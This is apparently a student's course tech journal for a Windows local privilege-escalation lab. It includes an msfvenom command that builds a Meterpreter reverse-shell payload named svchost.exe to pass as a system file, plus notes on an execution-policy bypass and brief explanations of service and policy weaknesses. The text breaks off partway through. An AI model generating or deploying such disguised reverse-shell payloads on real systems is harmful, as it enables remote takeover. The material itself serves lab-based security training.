# Task exploitation


##Creating malicious payload (which is a malicious file -executable, web script, etc.) and listener


# Creating a RAT

Objective: Create a RAT disguised as a normal executable.



msfvenom+ -p windows/meterpreter/reverse_tcp LHOST=10.0.17.67 LPORT=4444-f exe > svchost.exe

<img width="805" height="127" alt="image" src="https://github.com/user-attachments/assets/c8c3a781-5572-44b1-9c11-d8f9aaecc529" />


# Setting up the vulnerable VM

* Download the winlocalpriv_excalation.zip file on Canvas, the password is password.

* Unzip the file and run an elevated powershell prompt (run as admin) and continue to run:

`.\Setup-Lab.ps1 -BenignServicePath “./benign-service/benign-service.exe” -ExploitPayloadPath "exploit-payload/exploit-payload.exe" -LabUser "champuser"1




**# Tech journal submission**

1. Document the bypass method

The bypass method i used was `-ExecutionPolicy Bypass` along with the regular lines. The bypass command does not turn off security for the whole computer, but only applies to the script ran with that command.

<img width="958" height="98" alt="image" src="https://github.com/user-attachments/assets/fc41054a-d713-4465-8766-082d7b91826b" />


2. Document the 10 vulnerabilities to explain how it elevates privileges 

<img width="592" height="365" alt="image" src="https://github.com/user-attachments/assets/defd9469-0c95-4836-a7c0-4bfbdd781088" />

* Unquoted service path - When a service is created whose executable path, contains spaces and isn't enclosed within quotes. This leads to a vulnerability which allows a user to gain system privileges


*  AlwaysInstallElevated - Windows policy setting made to have any user install software packages with full administrator or SYSTEM privileges, however, attackers can use it to bypass controls and have instant system access.

* Creating service with weak permissions windows - This allows low privledged users (users other than admin or without clearence) to modify, hijack, or reconfigure the system.

* Creating service with weak registry permission - 


